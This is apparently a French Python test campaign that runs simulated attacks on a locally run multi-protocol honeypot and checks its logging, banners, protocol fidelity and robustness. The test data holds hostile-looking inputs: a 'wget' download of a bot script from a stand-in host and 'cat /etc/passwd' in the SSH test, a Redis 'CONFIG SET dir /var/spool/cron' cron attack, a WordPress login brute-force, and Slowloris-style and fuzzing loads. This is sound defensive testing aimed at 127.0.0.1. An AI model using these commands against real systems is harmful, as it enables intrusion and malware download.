"""Campagne de tests « boîte noire » contre le honeypot lancé en local (127.0.0.1 uniquement).

Usage : lancer `python -m src.main` (avec BIND_HOST=127.0.0.1 et TIMEOUT_CLIENT=5), puis `python tests/campagne_attaques.py`.
T26 (2e instance refusée) et T27 (clé SSH identique après redémarrage) se vérifient à la main.
Chaque test affiche OK / ÉCHEC / CONSTAT et le détail, et relit logs/events.jsonl.
"""
import ftplib
import http.client
import json
import socket
import sys
import threading
import time
from pathlib import Path

import paramiko

H = "127.0.0.1"
P = dict(HTTP=8080, SSH=2222, FTP=2121, REDIS=6379, MYSQL=3306, TELNET=2323, SMTP=2525,
         POP3=1110, LDAP=3890, RDP=3389, POSTGRESQL=5432, MUX=9000)
JOURNAL = Path(__file__).resolve().parents[1] / "logs" / "events.jsonl"
RESULTATS = []
#le honeypot est lancé avec TIMEOUT_CLIENT=5 pour la campagne (30 s par défaut)
TIMEOUT_CAMPAGNE = 5.0


def evts():
    if not JOURNAL.exists():
        return []
    return [json.loads(l) for l in JOURNAL.read_text(encoding="utf-8").splitlines() if l.strip()]


def attendre(cond, delai=4):
    fin = time.time() + delai
    while time.time() < fin:
        trouves = [e for e in evts() if cond(e)]
        if trouves:
            return trouves
        time.sleep(0.1)
    return []


def res(id_, nom, statut, detail):
    RESULTATS.append({"id": id_, "nom": nom, "statut": statut, "detail": detail})
    print(f"[{statut:7}] {id_} {nom}\n          {detail}", flush=True)


def tcp(port, envoi=None, lire=True, timeout=3):
    with socket.create_connection((H, port), timeout=timeout) as s:
        recu = b""
        if envoi is not None:
            s.sendall(envoi)
        if lire:
            try:
                recu = s.recv(4096)
            except socket.timeout:
                pass
        return recu


# ------------------------------------------------------------------ T01 ports
def t01():
    ouverts = []
    for nom, p in P.items():
        try:
            socket.create_connection((H, p), timeout=1).close()
            ouverts.append(nom)
        except OSError:
            pass
    ok = len(ouverts) == len(P)
    res("T01", "Les 12 ports d'écoute sont ouverts", "OK" if ok else "ÉCHEC", f"{len(ouverts)}/{len(P)} ouverts : {', '.join(ouverts)}")


# ------------------------------------------------------------------ SSH
def t02():
    b = tcp(P["SSH"]).decode(errors="replace").strip()
    statut = "CONSTAT" if "paramiko" in b.lower() else "OK"
    res("T02", "Bannière SSH (empreinte)", statut, f"Bannière envoyée : {b!r}" + (
        " -> révèle la bibliothèque paramiko : un scanner (ex. Shodan) identifie le honeypot immédiatement." if statut == "CONSTAT" else ""))


def ssh_client(user="root", pwd="Azerty123!"):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(H, P["SSH"], username=user, password=pwd, allow_agent=False, look_for_keys=False, timeout=10)
    return c


def t03():
    c = ssh_client("admin", "Azerty123!")
    ch = c.invoke_shell()
    ch.settimeout(3)
    time.sleep(0.5)
    ch.recv(4096)
    sortie = ""
    for cmd in ["whoami", "uname -a", "cat /etc/passwd", "wget http://exemple.invalid/bot.sh"]:
        ch.send(cmd + "\n")
        time.sleep(0.4)
        sortie += ch.recv(4096).decode(errors="replace")
    c.close()
    auth = attendre(lambda e: e["protocole"] == "SSH_AUTH" and e["donnees"].get("mot_de_passe") == "Azerty123!")
    cmds = [e["donnees"]["commande"] for e in attendre(lambda e: e["protocole"] == "SSH_CMD")]
    ok = auth and "wget http://exemple.invalid/bot.sh" in cmds and "root:x:0:0" in sortie
    res("T03", "SSH : identifiants + commandes envoyées d'un bloc", "OK" if ok else "ÉCHEC",
        f"Identifiants journalisés : {bool(auth)} ; commandes journalisées : {cmds[-4:]} ; le shell simulé répond (passwd, uname).")


def t04():
    """Un vrai humain (client ssh interactif) tape caractère par caractère."""
    c = ssh_client("humain", "test")
    ch = c.invoke_shell()
    ch.settimeout(2)
    time.sleep(0.5)
    ch.recv(4096)
    avant = len(evts())
    echo = b""
    for car in "id\r":
        ch.send(car)
        time.sleep(0.15)
        try:
            echo += ch.recv(4096)
        except socket.timeout:
            pass
    c.close()
    time.sleep(0.5)
    nouveaux = [e["donnees"]["commande"] for e in evts()[avant:] if e["protocole"] == "SSH_CMD"]
    ok = nouveaux == ["id"]
    res("T04", "SSH : frappe caractère par caractère (client ssh réel)", "OK" if ok else "ÉCHEC",
        f"Commande tapée : 'id' + Entrée. Journalisé : {nouveaux} ; renvoyé à l'écran : {echo!r}. "
        + ("" if ok else "Chaque touche est traitée comme une commande séparée (pas de tampon de ligne, pas d'écho) : "
           "un attaquant humain voit tout de suite que c'est un faux shell, et les logs sont découpés lettre par lettre."))


def t05():
    c = ssh_client("bot", "bot")
    try:
        _, out, _ = c.exec_command("uname -a", timeout=5)
        r = out.read().decode()
        statut, d = "OK", f"Réponse : {r!r}"
    except Exception as ex:
        statut, d = "ÉCHEC", (f"Refusé ({type(ex).__name__}: {ex}). Pas de check_channel_exec_request : "
                              "les bots qui font `ssh root@ip 'commande'` (très fréquent) ne sont pas capturés.")
    c.close()
    res("T05", "SSH : exécution directe (ssh user@hôte 'cmd')", statut, d)


def t06():
    t = paramiko.Transport((H, P["SSH"]))
    t.connect()
    cle = t.get_remote_server_key().get_fingerprint().hex()
    t.close()
    fichier = Path(__file__).resolve().parents[1] / "data" / "ssh_host_rsa_key"
    sur_disque = paramiko.RSAKey.from_private_key_file(str(fichier)).get_fingerprint().hex() if fichier.exists() else None
    ok = sur_disque == cle
    res("T06", "SSH : clé d'hôte persistante", "OK" if ok else "CONSTAT",
        f"Empreinte servie {cle[:16]}… ; clé enregistrée dans data/ssh_host_rsa_key : {'identique' if ok else 'absente ou différente'} "
        "(elle est rechargée au redémarrage, voir T27)")


# ------------------------------------------------------------------ FTP
def t07():
    import io, hashlib
    contenu = b"MZ-faux-malware-de-test"
    f = ftplib.FTP()
    f.connect(H, P["FTP"], timeout=5)
    f.login("utilisateur_ftp", "secret_ftp")
    try:
        f.storbinary("STOR malware.exe", io.BytesIO(contenu))
        upload = "réussi"
    except ftplib.all_errors as ex:
        upload = f"refusé ({ex})"
    f.quit()
    auth = attendre(lambda e: e["protocole"] == "FTP_AUTH" and e["donnees"].get("pass") == "secret_ftp")
    user_present = bool(auth) and auth[-1]["donnees"].get("utilisateur") == "utilisateur_ftp"
    fichier = attendre(lambda e: e["protocole"] == "FTP_FICHIER" and e["donnees"].get("sha256") == hashlib.sha256(contenu).hexdigest())
    ok = auth and user_present and fichier
    res("T07", "FTP : login + upload d'un fichier avec un vrai client (ftplib)", "OK" if ok else "ÉCHEC",
        f"Upload via le mode passif : {upload} ; identifiant + mot de passe journalisés : {user_present} ; "
        f"fichier capturé (taille + SHA-256) : {bool(fichier)}")


def t08():
    with socket.create_connection((H, P["FTP"]), timeout=3) as s:
        s.recv(1024)
        s.sendall(b"PWD\r\n")
        r = s.recv(1024)
    statut = "CONSTAT" if r.startswith(b"257") else "OK"
    res("T08", "FTP : commande avant authentification", statut,
        f"PWD sans login -> {r!r}" + (" : accepté sans être connecté (un vrai ProFTPD répond 530)." if statut == "CONSTAT" else ""))


def t09():
    with socket.create_connection((H, P["FTP"]), timeout=3) as s:
        s.recv(1024)
        s.sendall(b"USER a\r\nPASS motdepasse_pipeline\r\n")
        time.sleep(0.5)
        r = s.recv(1024)
    e = attendre(lambda e: e["protocole"] == "FTP_AUTH" and "pipeline" in e["donnees"].get("pass", ""), delai=1.5)
    res("T09", "FTP : deux commandes dans le même paquet", "OK" if e else "ÉCHEC",
        f"Réponse : {r!r} ; mot de passe journalisé : {bool(e)}"
        + ("" if e else " -> le serveur lit par paquet et pas par ligne : USER+PASS envoyés ensemble ne sont pas compris."))


# ------------------------------------------------------------------ HTTP
def req_http(meth, chemin, corps=None, headers=None):
    c = http.client.HTTPConnection(H, P["HTTP"], timeout=5)
    c.request(meth, chemin, body=corps, headers=headers or {})
    r = c.getresponse()
    data = r.status, r.read().decode(errors="replace")
    c.close()
    return data


def t10():
    s1, b1 = req_http("GET", "/wp-login.php")
    s2, b2 = req_http("GET", "/.env")
    s3, b3 = req_http("GET", "/page-qui-n-existe-pas")
    ok = s1 == 200 and "WordPress" in b1 and "DB_PASS" in b2 and s3 == 404
    res("T10", "HTTP : faux WordPress, faux .env, 404", "OK" if ok else "ÉCHEC",
        f"/wp-login.php -> {s1} ; /.env -> {s2} ({b2.strip()[:40]}…) ; page inconnue -> {s3}")


def t11():
    req_http("POST", "/wp-login.php", "log=admin&pwd=MotDePasseWP", {"Content-Type": "application/x-www-form-urlencoded",
                                                                 "User-Agent": "Mozilla/5.0 (BotTest)"})
    e = attendre(lambda e: e["protocole"] == "HTTP" and "MotDePasseWP" in e["donnees"].get("payload", ""))
    ua = any("BotTest" in json.dumps(x) for x in evts())
    statut = "OK" if e and ua else ("CONSTAT" if e else "ÉCHEC")
    res("T11", "HTTP : brute-force du formulaire WordPress", statut,
        f"POST envoyé par http.client ; identifiants capturés : {bool(e)} ; User-Agent capturé : {ua}"
        + ("" if ua else " -> les en-têtes (User-Agent, Host…) ne sont pas journalisés, alors que c'est l'info clé pour reconnaître un bot."))


def t12():
    corps = "A" * 5000 + "FIN_DU_CORPS"
    try:
        req_http("POST", "/upload", corps)
    except Exception:
        pass
    e = attendre(lambda e: e["protocole"] == "HTTP" and e["donnees"].get("chemin") == "/upload")
    taille = len(e[-1]["donnees"]["payload"]) if e else 0
    complet = e and "FIN_DU_CORPS" in e[-1]["donnees"]["payload"]
    res("T12", "HTTP : gros corps de requête (5 Ko)", "OK" if complet else "CONSTAT",
        f"Octets du corps journalisés : {taille}/{len(corps)}" + ("" if complet else " -> lecture unique de 2048 octets, le reste est perdu (payload d'exploit tronqué)."))


# ------------------------------------------------------------------ Redis
def t13():
    with socket.create_connection((H, P["REDIS"]), timeout=3) as s:
        s.sendall(b"AUTH MonMotDePasseSecret\r\n"); r1 = s.recv(64)
        s.sendall(b"PING\r\n"); r2 = s.recv(64)
        s.sendall(b"CONFIG SET dir /var/spool/cron\r\n"); r3 = s.recv(64)
    e = [x["donnees"]["commande"] for x in attendre(lambda e: e["protocole"] == "REDIS_CMD" and "MONMOTDEPASSE" in e["donnees"]["commande"].upper())]
    casse_ok = any("MonMotDePasseSecret" in c for c in e)
    res("T13", "Redis : AUTH + PING + CONFIG SET (attaque cron classique)", "OK" if casse_ok else "CONSTAT",
        f"Réponses : {r1!r} {r2!r} {r3!r} ; journalisé : {e[-1] if e else None!r}"
        + ("" if casse_ok else " -> la commande est mise en MAJUSCULES avant d'être journalisée : le vrai mot de passe testé est perdu."))


def t14():
    with socket.create_connection((H, P["REDIS"]), timeout=3) as s:
        s.sendall(b"SET cle INFORMATIONS\r\n")
        r = s.recv(256)
    statut = "CONSTAT" if r.startswith(b"$") else "OK"
    res("T14", "Redis : détection par sous-chaîne", statut,
        f"`SET cle INFORMATIONS` -> {r!r}" + (" : la réponse d'INFO est renvoyée car « INFO » apparaît dans la valeur (test `in` au lieu du 1er mot)." if statut == "CONSTAT" else ""))


# ------------------------------------------------------------------ MySQL
def t15():
    import pymysql
    code = None
    try:
        pymysql.connect(host=H, port=P["MYSQL"], user="root", password="mysql_pass", connect_timeout=5, read_timeout=5)
        d = "Connexion acceptée ?!"
    except pymysql.err.OperationalError as ex:
        code, d = ex.args[0], f"Le vrai client pymysql reçoit : {ex}"
    except Exception as ex:
        d = f"Le vrai client plante : {type(ex).__name__}: {ex}"
    e = attendre(lambda e: e["protocole"] == "MYSQL_AUTH" and e["donnees"].get("utilisateur") == "root")
    ok = code == 1045 and e
    res("T15", "MySQL : connexion avec un vrai client (pymysql)", "OK" if ok else "ÉCHEC",
        d + f" ; utilisateur 'root' journalisé : {bool(e)}" + (f" ; hash du mot de passe : {e[-1]['donnees'].get('hash_mot_de_passe', '')[:16]}…" if e else ""))


def t16():
    from src.services.honeypot_mysql import construire_handshake, construire_erreur_acces
    g, err = construire_handshake(), construire_erreur_acces("root", "127.0.0.1")
    lg_ann, lg_reelle = int.from_bytes(g[:3], "little"), len(g) - 4
    le_ann, le_reelle = int.from_bytes(err[:3], "little"), len(err) - 4
    ok = lg_ann == lg_reelle and le_ann == le_reelle
    res("T16", "MySQL : cohérence des longueurs de paquets", "OK" if ok else "CONSTAT",
        f"Handshake : longueur annoncée {lg_ann} / réelle {lg_reelle} ; erreur : annoncée {le_ann} / réelle {le_reelle}")


# ------------------------------------------------------------------ génériques
def t17():
    out = {}
    out["SMTP"] = tcp(P["SMTP"])
    out["POP3"] = tcp(P["POP3"])
    out["TELNET"] = tcp(P["TELNET"])
    with socket.create_connection((H, P["SMTP"]), timeout=3) as s:
        s.recv(1024)
        s.sendall(b"EHLO attaquant.test\r\n"); s.recv(1024)
        s.sendall(b"MAIL FROM:<spam@test>\r\n"); s.recv(1024)
        s.sendall(b"RCPT TO:<victime@test>\r\n"); s.recv(1024)
    e = attendre(lambda e: e["protocole"] == "SMTP" and len(e["donnees"]["charge_utile"]) == 3)
    res("T17", "Telnet / SMTP / POP3 : bannières + capture", "OK" if e else "ÉCHEC",
        "Bannières : " + " | ".join(f"{k}={v[:40]!r}" for k, v in out.items()) + f" ; 3 commandes SMTP journalisées : {bool(e)}")


def t18():
    r = tcp(P["RDP"], b"\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00")
    attendu = b"\x03\x00\x00\x13\x0e\xd0\x00\x00\x12\x34\x00\x02\x09\x08\x00\x00\x00\x00\x00"
    statut = "OK" if r[:len(attendu)] == attendu else "ÉCHEC"
    res("T18", "RDP : paquet binaire de réponse", statut,
        f"Reçu {len(r)} octets : {r.hex(' ')}" + ("" if statut == "OK" else
        " -> la bannière binaire est stockée en str et encodée en UTF-8 : l'octet 0xd0 devient c3 90, le paquet est corrompu "
        "(et le leurre renvoie aussi le texte « 500 Command not recognized » sur un protocole binaire)."))


def t19():
    r = tcp(P["POSTGRESQL"], b"\x00\x00\x00\x08\x04\xd2\x16\x2f")
    ann = int.from_bytes(r[1:5], "big") if len(r) >= 5 else -1
    reelle = len(r) - 1
    res("T19", "PostgreSQL : message d'erreur", "OK" if ann == reelle else "CONSTAT",
        f"Reçu : {r[:60]!r} ; longueur annoncée {ann} / réelle {reelle}"
        + ("" if ann == reelle else " -> longueur incohérente, un client psql affiche une erreur de protocole au lieu de « no pg_hba.conf entry »."))


def t20():
    s = socket.create_connection((H, P["TELNET"]), timeout=3)
    s.recv(1024)
    s.sendall(b"root\r\n")
    s.recv(1024)
    s.close()  # le client coupe après 1 seule commande
    e = attendre(lambda e: e["protocole"] == "TELNET" and any("root" in x for x in e["donnees"]["charge_utile"]))
    s2 = socket.create_connection((H, P["TELNET"]), timeout=3)
    s2.recv(1024)
    s2.sendall(b"admin_muet\r\n")
    s2.recv(1024)
    time.sleep(6)  # le client reste connecté sans rien dire
    e2 = attendre(lambda e: e["protocole"] == "TELNET" and any("admin_muet" in x for x in e["donnees"]["charge_utile"]), delai=1)
    s2.close()
    res("T20", "Générique : journalisation si le client reste connecté", "OK" if e2 else "CONSTAT",
        f"Client qui coupe : journalisé = {bool(e)} ; client qui reste ouvert 6 s : journalisé = {bool(e2)}"
        + ("" if e2 else " -> l'événement n'est écrit qu'à la fin (3 échanges ou déconnexion) et recv() n'a pas de timeout : "
           "si l'attaquant laisse la session ouverte, rien n'est journalisé et le thread reste bloqué pour toujours."))


# ------------------------------------------------------------------ multiplexeur
def t21():
    t = paramiko.Transport((H, P["MUX"]))
    t.connect(username="mux_user", password="mux_pass")
    ok_ssh = t.is_authenticated()
    t.close()
    r_tls = tcp(P["MUX"], b"\x16\x03\x01\x00\x05hello")
    r_smtp = tcp(P["MUX"], b"EHLO x\r\n")
    time.sleep(0.5)
    dets = [e["donnees"]["protocole_detecte"] for e in evts() if e["protocole"] == "MUX_DETECTION"]
    raw_tls = attendre(lambda e: e["protocole"] == "RAW_TLS")
    ok = ok_ssh and "SSH" in dets and "TLS" in dets and "SMTP" in dets and raw_tls
    res("T21", "Multiplexeur : SSH, TLS et SMTP sur le port 9000", "OK" if ok else "ÉCHEC",
        f"SSH via 9000 authentifié : {ok_ssh} ; TLS capturé en brut : {bool(raw_tls)} ; SMTP -> bannière {r_smtp[:30]!r}")


# ------------------------------------------------------------------ robustesse
def t22():
    erreurs = []
    #au plus 40 connexions ouvertes en même temps : la limite volontaire est de 50 par IP (MAX_CONNEXIONS_PAR_IP)
    sem = threading.Semaphore(40)
    def un(i):
        with sem:
            try:
                with socket.create_connection((H, P["REDIS"]), timeout=5) as s:
                    s.sendall(f"PING charge_{i}\r\n".encode()); s.recv(64)
            except Exception as ex:
                erreurs.append(str(ex))
    avant = len(evts())
    th = [threading.Thread(target=un, args=(i,)) for i in range(200)]
    [x.start() for x in th]; [x.join() for x in th]
    time.sleep(1)
    lignes = JOURNAL.read_text(encoding="utf-8").splitlines()
    invalides = 0
    for l in lignes:
        try: json.loads(l)
        except ValueError: invalides += 1
    nouveaux = len(evts()) - avant
    ok = nouveaux >= 200 and invalides == 0
    res("T22", "Charge : 200 connexions (40 simultanées) sur Redis", "OK" if ok else "ÉCHEC",
        f"Événements écrits : {nouveaux}/200 ; lignes JSON invalides dans tout le journal : {invalides} ; erreurs réseau : {len(erreurs)}")


def t23():
    sockets = []
    for _ in range(100):
        try:
            sockets.append(socket.create_connection((H, P["FTP"]), timeout=3))
        except OSError:
            break
    time.sleep(0.5)
    def ouvertes():
        n = 0
        for s in sockets:
            try:
                s.settimeout(0.1)
                while True:
                    d = s.recv(1024)
                    if d == b"":
                        break
            except socket.timeout:
                n += 1
            except OSError:
                pass
        return n
    acceptees = ouvertes()
    time.sleep(TIMEOUT_CAMPAGNE + 3)
    encore = ouvertes()
    for s in sockets:
        s.close()
    ok = acceptees <= 50 and encore == 0
    res("T23", "Robustesse : 100 connexions inactives (type Slowloris)", "OK" if ok else "CONSTAT",
        f"Connexions gardées par le serveur : {acceptees}/100 (limite 50 par IP, les autres coupées aussitôt) ; "
        f"encore ouvertes après {TIMEOUT_CAMPAGNE + 3:.0f} s : {encore} (TIMEOUT_CLIENT={TIMEOUT_CAMPAGNE:.0f} s)")


def t24():
    import random
    random.seed(1)
    for nom, p in P.items():
        for _ in range(5):
            try:
                tcp(p, bytes(random.getrandbits(8) for _ in range(random.randint(1, 3000))), timeout=1)
            except Exception:
                pass
    time.sleep(1)
    vivants = 0
    for p in P.values():
        try:
            socket.create_connection((H, p), timeout=1).close(); vivants += 1
        except OSError:
            pass
    res("T24", "Fuzzing : 60 paquets aléatoires sur tous les ports", "OK" if vivants == len(P) else "ÉCHEC",
        f"Services toujours en vie après le fuzzing : {vivants}/{len(P)}")


def t25():
    try:
        ip_lan = socket.gethostbyname(socket.gethostname())
        socket.create_connection((ip_lan, P["SSH"]), timeout=1).close()
        res("T25", "Isolation : écoute limitée à 127.0.0.1", "ÉCHEC", f"Accessible depuis {ip_lan}")
    except OSError:
        res("T25", "Isolation : écoute limitée à 127.0.0.1", "OK", "BIND_HOST=127.0.0.1 respecté : le port SSH n'est pas joignable depuis l'IP réseau du PC")


if __name__ == "__main__":
    sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
    for t in [t01, t02, t03, t04, t05, t06, t07, t08, t09, t10, t11, t12, t13, t14, t15, t16,
              t17, t18, t19, t20, t21, t22, t23, t24, t25]:
        try:
            t()
        except Exception as ex:
            res(t.__name__.upper(), t.__doc__ or t.__name__, "ERREUR", f"{type(ex).__name__}: {ex}")
    JOURNAL.with_name("resultats_campagne.json").write_text(json.dumps(RESULTATS, ensure_ascii=False, indent=2), encoding="utf-8")
    from collections import Counter
    print("\nBilan :", dict(Counter(r["statut"] for r in RESULTATS)))
